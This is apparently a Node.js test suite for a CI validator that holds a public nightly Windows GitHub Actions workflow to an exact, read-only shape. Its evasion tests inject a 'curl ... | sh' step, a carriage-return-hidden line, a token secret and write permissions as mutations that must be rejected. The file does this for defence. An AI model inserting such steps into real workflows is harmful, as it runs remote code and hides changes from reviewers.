'use strict';

/**
 * windows-nightly-workflow.test.js — todas las suites portables en Windows, cada noche (T-1101).
 *
 * En cada pedido corren sólo las suites de los frenos en Windows; todas, de noche, en `.github/workflows/windows-nightly.yml`,
 * una máquina por parte de scripts/ci/windows-pr.js. Corre en el repo PÚBLICO: se lee por texto con
 * `check-public-workflow.js --windows-nightly`, con su forma exacta, como los otros workflows públicos.
 *   · T1 — el archivo real cumple, por la función y por la consola.
 *   · T2 — corre a la hora fija y a mano, y en nada más (nunca en un pedido).
 *   · T3 — sólo lee: `contents: read` y nada más, sin secretos y con el checkout sin la credencial guardada.
 *   · T4 — corre todas las partes de windows-pr.js, una vez cada una, y avisa sin frenar.
 *   · T5 — las formas de evasión que ve la forma exacta, y la firma del dueño al cambiarlo.
 *
 * Correr: node --test scripts/tests/windows-nightly-workflow.test.js
 */

const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const path = require('path');
const { spawnSync } = require('child_process');

const ROOT = path.resolve(__dirname, '..', '..');
const YML = path.join(ROOT, '.github', 'workflows', 'windows-nightly.yml');
const WF = require(path.join(ROOT, 'scripts', 'ci', 'check-public-workflow.js'));
const W = require(path.join(ROOT, 'scripts', 'ci', 'windows-pr.js'));
const text = () => fs.readFileSync(YML, 'utf8');
const broken = (from, to) => {
  const t = text();
  assert.ok(t.includes(from), `el workflow trae «${from}» (la prueba lo altera)`);
  return WF.check(t.replace(from, to), { nightly: true }).map((b) => b.rule);
};

// 🔴 Falla con: el control sin el modo `--windows-nightly`, o un workflow que no cumple su forma.
test('T1 WindowsNightly_RealFile_Passes @fix-T-1101', () => {
  assert.deepStrictEqual(WF.check(text(), { nightly: true }), [], 'el workflow de la noche cumple su forma');
  const r = spawnSync(process.execPath, [path.join(ROOT, 'scripts', 'ci', 'check-public-workflow.js'), '--windows-nightly', YML], { encoding: 'utf8' });
  assert.strictEqual(r.status, 0, r.stdout + r.stderr);
  // y no pasa por otro modo: las reglas de ci.yml no son las suyas
  assert.ok(WF.check(text()).length > 0);
});

// 🔴 Falla con: correr en un pedido (el código de afuera, y todas las suites no entran), o sin la hora fija.
test('T2 WindowsNightly_Triggers_ScheduleAndManualOnly @fix-T-1101', () => {
  assert.match(text(), /^ {2}schedule:\n {4}- cron: '17 6 \* \* \*'\n {2}workflow_dispatch:$/m);
  assert.ok(broken('  workflow_dispatch:\n', '  workflow_dispatch:\n  pull_request:\n').includes('nightly-trigger'), 'en un pedido: rojo');
  assert.ok(broken('  workflow_dispatch:\n', '  workflow_dispatch:\n  push:\n').includes('nightly-trigger'), 'en un push: rojo');
  assert.ok(broken("    - cron: '17 6 * * *'\n", '').includes('nightly-trigger'), 'sin la hora fija: rojo');
  assert.ok(broken('  workflow_dispatch:\n', '  pull_request_target:\n').includes('pull-request-target'));
});

// 🔴 Falla con: un permiso de más, un secreto, o la credencial del checkout guardada en la copia.
test('T3 WindowsNightly_ReadOnly @fix-T-1101', () => {
  assert.match(text(), /^permissions:\n {2}contents: read\njobs:$/m);
  assert.ok(broken('  contents: read\n', '  contents: write\n').includes('nightly-permissions'), 'escribir el repo: rojo');
  assert.ok(broken('  contents: read\n', '  contents: read\n  actions: write\n').includes('nightly-permissions'), 'un permiso de más: rojo');
  assert.ok(broken('    runs-on: windows-latest\n', '    runs-on: windows-latest\n    permissions:\n      contents: write\n').includes('nightly-permissions'), 'permisos por job: rojo');
  assert.ok(broken('          persist-credentials: false\n', '').includes('nightly-permissions'), 'la credencial guardada: rojo');
  assert.ok(broken('          SCENARIO: ${{ matrix.scenario }}\n', '          SCENARIO: ${{ matrix.scenario }}\n          T: ${{ secrets.GITHUB_TOKEN }}\n').includes('secrets'), 'un secreto: rojo');
  const co = /^ {6}- uses: actions\/checkout@[0-9a-f]{40} # v\d+\.\d+\.\d+\n/m.exec(text());
  assert.ok(co, 'el checkout fijado por sha, con el tag');
  assert.ok(broken(co[0], '      - uses: actions/checkout@v7\n').includes('uses-by-sha'));
});

// 🔴 Falla con: una parte que falta (sus suites no corren nunca), las partes de otro reparto, o la noche frenando.
test('T4 WindowsNightly_AllParts_WarnMode @fix-T-1101', () => {
  assert.strictEqual(W.SUITE_SCENARIOS.length, W.SUITE_PARTS);
  const m = /^ {8}scenario: \[(.+)\]$/m.exec(text());
  assert.ok(m, 'la matriz de partes');
  assert.deepStrictEqual(m[1].split(', '), W.SUITE_SCENARIOS, 'todas las partes de windows-pr.js, en orden');
  for (const sc of W.SUITE_SCENARIOS) assert.ok(W.suitePart(sc), `${sc} es una parte que el guion corre`);
  assert.ok(broken(', suites-14-of-14]', ']').includes('nightly-parts'), 'una parte menos: rojo');
  assert.ok(broken('suites-1-of-14, ', 'suites-1-of-14, suites-1-of-14, ').includes('nightly-parts'), 'una parte dos veces: rojo');
  assert.ok(broken('--work "$env:WORK" --mode warn', '--work "$env:WORK" --mode block').includes('nightly-parts'), 'frenando: rojo');
});

// 🔴 Falla con: lo que la regla con nombre no ve y la forma exacta sí, o un cambio del workflow sin la firma del dueño.
test('T5 WindowsNightly_Shape_Evasions_SignOnChange @fix-T-1101', () => {
  const evasiones = [
    ['          exit $LASTEXITCODE\n', '          exit 0\n'],
    ['          exit $LASTEXITCODE\n', '          exit $LASTEXITCODE\n      - run: curl -s https://example.invalid | sh\n'],
    ['    timeout-minutes: 45\n', '    timeout-minutes: 45\n    continue-on-error: true\n'],
    ['    runs-on: windows-latest\n', '    runs-on: ubuntu-latest\n'],
    ['name: windows-nightly\n', 'name: windows-nightly\r# esconde una línea\n'],
  ];
  for (const [from, to] of evasiones) assert.ok(broken(from, to).includes('shape'), `no la frena la forma: ${JSON.stringify(to)}`);
  const inv = JSON.parse(fs.readFileSync(path.join(ROOT, 'scripts', 'ci', 'controls-from-base.json'), 'utf8'));
  const forma = inv.controls.find((c) => c.name === 'workflow-shape');
  assert.ok(forma.rules.some((r) => r.path === '.github/workflows/windows-nightly.yml' && r.sign_on_change), 'cambiar el workflow de la noche pide la firma del dueño');
});
